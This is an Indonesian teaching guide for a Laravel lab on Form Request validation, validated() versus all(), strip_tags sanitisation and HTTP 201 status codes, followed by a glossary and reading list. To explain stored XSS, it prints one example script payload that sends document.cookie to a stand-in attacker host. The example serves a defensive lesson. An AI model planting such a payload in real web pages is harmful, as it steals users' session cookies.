Bagian ini membedah secara mendalam **setiap method validasi, sanitasi, dan lifecycle HTTP** yang digunakan dalam Latihan 5b.

### 1. Bedah Form Request Lifecycle & Dependency Injection

Bagaimana Laravel mengeksekusi `StoreMessageRequest $request` sebelum method controller berjalan?

```
1. HTTP Request Datang ➔ Laravel Service Container mendeteksi type-hint `StoreMessageRequest`.
2. Container membuat instance `StoreMessageRequest` dan memanggil method `authorize()`.
   - Jika FALSE ➔ Langsung melempar `AuthorizationException` (HTTP 403 Forbidden).
   - Jika TRUE  ➔ Melanjutkan ke langkah 3.
3. Container memanggil method `rules()` dan memvalidasi seluruh input request.
   - Jika GAGAL ➔ Memanggil `failedValidation()` yang melempar `HttpResponseException` (HTTP 422).
     Kode di dalam method controller SAMA SEKALI TIDAK PERNAH DIJALANKAN.
   - Jika LOLOS ➔ Memanggil method controller `storeMessage(StoreMessageRequest $request)`.
```

* **Keuntungan Arsitektural:** Method controller dijamin hanya menerima data yang 100% bersih, valid, dan berwenang.

---

### 2. Bedah Method `$request->validated()` vs `$request->all()`

* **`$request->all()` (Berbahaya ⚠️):**
  Mengambil seluruh parameter yang dikirim oleh klien melalui HTTP body, termasuk parameter ilegal yang disusupkan peretas (contoh: hacker menambahkan `is_read=1` atau `role=admin`).
* **`$request->validated()` (Standar Industri 🟢):**
  **HANYA** mengambil data dari field yang terdaftar secara resmi di dalam method `rules()`. Parameter tak dikenal lainnya akan otomatis dibuang!
* **Contoh:**
  Jika klien mengirim:
  ```json
  {
    "sender_name": "Budi",
    "sender_email": "budi@mail.com",
    "subject": "Tanya",
    "body": "Isi pesan lebih dari 10 karakter",
    "is_read": true,
    "role": "admin"
  }
  ```
  Maka `$request->validated()` hanya akan menghasilkan array berisi 4 field: `sender_name`, `sender_email`, `subject`, dan `body`. Field `is_read` dan `role` **dibuang otomatis**.

---

### 3. Bedah Sanitasi Data Anti-XSS (`strip_tags`)

* **Apa Itu Stored XSS (Cross-Site Scripting)?**
  Serangan di mana peretas memasukkan skrip JavaScript berbahaya ke dalam formulir input, misalnya pada kolom `body`:
  ```html
  <script>fetch('https://hacker.com/steal?cookie=' + document.cookie)</script>
  ```
  Jika pesan ini disimpan mentah-mentah ke database dan kemudian dibuka oleh Admin portofolio di panel admin (Latihan 7 nanti), skrip jahat tersebut akan otomatis tereksekusi di browser Admin!
* **Mekanisme `strip_tags($string)`:**
  Fungsi native PHP ini memindai seluruh string dan mencopot semua tag HTML (`<script>`, `<iframe>`, `<a>`, `<div>`), menyisakan teks murni yang tidak berbahaya sebelum disimpan ke MySQL.

---

### 4. Bedah Perintah Artisan: `php artisan make:request StoreMessageRequest`

* **Fungsi:** Membuat cetak biru Form Request di folder `app/Http/Requests/`.
* **Struktur Bawaan yang Dihasilkan:**
  1. `authorize()`: Mengatur kebijakan otorisasi (Gate/Policy).
  2. `rules()`: Array asosiatif berisi aturan validasi Laravel.
* **Kapan Menggunakan Form Request vs Inline `$request->validate()`?**
  * Gunakan **Inline Validate** hanya untuk skrip controller sederhana 1 aksi.
  * Gunakan **Form Request** untuk seluruh endpoint RESTful API industri yang memerlukan kustomisasi pesan error, sanitasi data kompleks, atau validasi multi-kondisi.

---

### 5. Bedah Status Code HTTP 201 Created vs 200 OK

Mengapa kita menggunakan `201` dan bukan `200`?
* **RFC 7231 (HTTP Specification):**
  * Status **`200 OK`** menandakan permintaan berhasil, namun tidak ada sumber daya (*resource*) baru yang diciptakan.
  * Status **`201 Created`** secara spesifik menandakan bahwa permintaan berhasil dan menghasilkan satu atau lebih sumber daya baru di server (memiliki ID baru di database).
* Di industri, tim frontend (React/Vue/Mobile) sering kali menggunakan pengecekan status code spesifik:
  ```javascript
  if (response.status === 201) {
      alert("Pesan berhasil dibuat!");
  }
  ```
  Jika server mengembalikan 200, frontend mungkin menganggap respons tidak menghasilkan data baru.

---

## 📚 GLOSARIUM ISTILAH PENTING & REFERENSI BELAJAR MANDIRI

### 1. Kamus Istilah Kunci (Glossary)

| Istilah | Penjelasan Konseptual | Mengapa Penting Diketahui? |
|:---|:---|:---|
| **HTTP POST** | Method HTTP yang dirancang untuk mengirimkan data ke server guna menciptakan (*create*) entitas data baru atau memproses aksi yang mengubah *state* sistem. | Berbeda dengan GET yang idempoten (bisa dipanggil berkali-kali tanpa ubah data), POST mengubah isi basis data. |
| **Form Request** | Kelas khusus di Laravel yang mengenkapsulasi logika validasi dan otorisasi dari sebuah HTTP request sebelum masuk ke Controller. | Memisahkan urusan (*Separation of Concerns*) sehingga controller tetap ramping, bersih, dan mudah dirawat. |
| **HTTP 422 Unprocessable Entity** | Kode status HTTP standar WebDAV/REST yang menandakan server memahami tipe konten request, namun tidak dapat memprosesnya karena pelanggaran aturan semantik data. | Menjadi standar de-facto seluruh API modern untuk mengembalikan rincian kegagalan validasi formulir. |
| **Rate Limiting (Throttle)** | Pembatasan jumlah request yang dapat dilakukan oleh sebuah alamat IP atau akun pengguna dalam periode waktu tertentu. | Mencegah serangan *Brute Force*, *Denial of Service (DoS)*, dan spamming formulir kontak oleh bot otomatis. |
| **Data Sanitization** | Proses membersihkan data input pengguna dari karakter, tag, atau format berbahaya sebelum diproses oleh aplikasi atau disimpan ke database. | Garis pertahanan pertama dari serangan *Cross-Site Scripting (XSS)* dan *SQL Injection*. |
| **Happy Path vs Unhappy Path** | Dua skenario utama pengujian: *Happy Path* (alur normal saat seluruh data benar dan sistem sukses), sedangkan *Unhappy Path* (alur saat data salah atau sistem mengalami kendala). | Pengujian software yang baik tidak hanya menguji skenario sukses, melainkan wajib menguji skenario penanganan kesalahan. |
| **Method Injection** | Pola desain *Dependency Injection* di mana Laravel secara otomatis menginstansiasi dan menyuntikkan objek ketergantungan melalui parameter method controller. | Menghilangkan kebutuhan membuat objek secara manual dengan kata kunci `new`. |

---

### 2. Tautan Referensi Belajar Terpilih

#### 🇮🇩 Referensi Berbahasa Indonesia (Mudah Dipahami untuk Pemula)
1. **[SantriKoding — Tutorial Laravel Form Request Validation Lengkap](https://santrikoding.com/tutorial-laravel-11-form-request-validation)**  
   *Panduan praktis membuat Form Request di Laravel modern lengkap dengan pesan kustom bahasa Indonesia.*
2. **[Web Programming UNPAS (WPU) — Validasi Data & Form Handling](https://www.youtube.com/playlist?list=PLFIM0718LjIVU_b6F-pT2Aevy_pUe_r1c)**  
   *Penjelasan konsep validasi web dari Pak Sandhika Galih, membahas mengapa validasi di sisi server (backend) wajib ada meskipun sudah ada validasi di frontend.*
3. **[Petani Kode — Pengenalan Kode Status HTTP pada Web Development](https://www.petanikode.com/http-status-code/)**  
   *Ulasan visual mengenai kelompok status code 2xx, 3xx, 4xx, dan 5xx.*
4. **[Duniailkom — Keamanan Aplikasi Web: Memahami Bahaya XSS](https://www.duniailkom.com/tutorial-form-php-mengenal-bahaya-cross-site-scripting-xss/)**  
   *Artikel mendalam tentang cara hacker menyusupkan skrip jahat dan cara menangkalnya.*

#### 🌐 Referensi Resmi & Standar Global (Dokumentasi Utama)
1. **[Dokumentasi Resmi Laravel — Validation Rules](https://laravel.com/docs/validation#available-validation-rules)**  
   *Daftar lengkap seluruh aturan validasi bawaan Laravel (`required`, `email`, `unique`, `numeric`, `date`, `file`, dll).*
2. **[Dokumentasi Resmi Laravel — Form Request Validation](https://laravel.com/docs/validation#form-request-validation)**  
   *Panduan resmi penggunaan kelas Form Request, kustomisasi pesan error, dan manipulasi atribut.*
3. **[Postman Documentation — Sending Data with POST Requests](https://learning.postman.com/docs/sending-requests/create-requests/)**  
   *Panduan resmi mengirim payload JSON di Postman dan menganalisis status respons.*
4. **[Mozilla MDN Web Docs — 422 Unprocessable Entity](https://developer.mozilla.org/en-US/docs/Web/HTTP/Status/422)**  
   *Penjelasan standar protokol HTTP tentang kapan menggunakan status 422.*

---

*Dokumen ini adalah panduan belajar, bukan soal ujian. Manfaatkan semua referensi yang tersedia dan jangan ragu untuk bertanya kepada dosen dan asisten praktikum jika ada yang belum dipahami.* 🚀
